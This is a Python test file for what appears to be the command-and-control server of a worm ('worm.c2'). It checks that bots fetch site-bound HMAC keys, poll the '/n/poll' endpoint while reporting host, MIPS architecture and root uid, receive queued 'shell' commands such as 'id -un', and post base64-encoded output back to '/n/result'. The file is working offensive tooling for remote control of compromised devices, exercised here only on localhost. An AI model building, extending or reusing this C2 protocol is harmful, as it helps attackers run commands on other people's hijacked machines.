import base64
import hashlib
import hmac
import json
import secrets
import threading
import unittest
import urllib.error
import urllib.parse
import urllib.request

from worm import c2


class Native(unittest.TestCase):
    def setUp(self):
        self.secret = secrets.token_bytes(16)
        self.site = "127.0.0.1:9999"
        self.state, self.srv = c2.serve(self.secret, 0)
        threading.Thread(target=self.srv.serve_forever, args=(0.1,), daemon=True).start()
        self.base = f"http://127.0.0.1:{self.srv.server_address[1]}"

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()

    def get(self, path):
        return urllib.request.urlopen(self.base + path, timeout=5)

    def key(self):
        return self.get("/n/key?site=" + urllib.parse.quote(self.site)).read().decode()

    def poll(self, key):
        return self.get("/n/poll?site=%s&key=%s&host=h&arch=mipsel&uid=0" %
                        (urllib.parse.quote(self.site), key)).read().decode()

    def test_poll_needs_key(self):
        with self.assertRaises(urllib.error.HTTPError) as err:
            self.poll("bad")
        self.assertEqual(err.exception.code, 403)

    def test_command_roundtrip(self):
        key = self.key()
        self.assertEqual(self.poll(key), "")
        self.state.command(self.site, "shell", "id -un")
        line = self.poll(key)
        cid, module, arg = line.strip().split("\t")
        self.assertEqual(module, "shell")
        self.assertEqual(base64.b64decode(arg), b"id -un")
        payload = urllib.parse.quote(base64.b64encode(b"user\n42\n").decode())
        self.assertEqual(self.get(f"/n/result?site={urllib.parse.quote(self.site)}"
                                  f"&key={key}&id={cid}&m=shell&r={payload}").read(), b"ok")
        row = [h for h in self.state.snapshot()["hosts"] if h["site"] == self.site][0]
        self.assertEqual(row["results"][-1]["r"], "user\n42\n")
        self.assertEqual(row["info"]["arch"], "mipsel")

    def test_key_is_stable_and_site_bound(self):
        key = self.key()
        want = hmac.new(self.secret, ("n:" + self.site).encode(), hashlib.sha256).hexdigest()[:16]
        self.assertEqual(key, want)
        other = self.get("/n/key?site=other").read().decode()
        self.assertNotEqual(key, other)


if __name__ == "__main__":
    unittest.main()
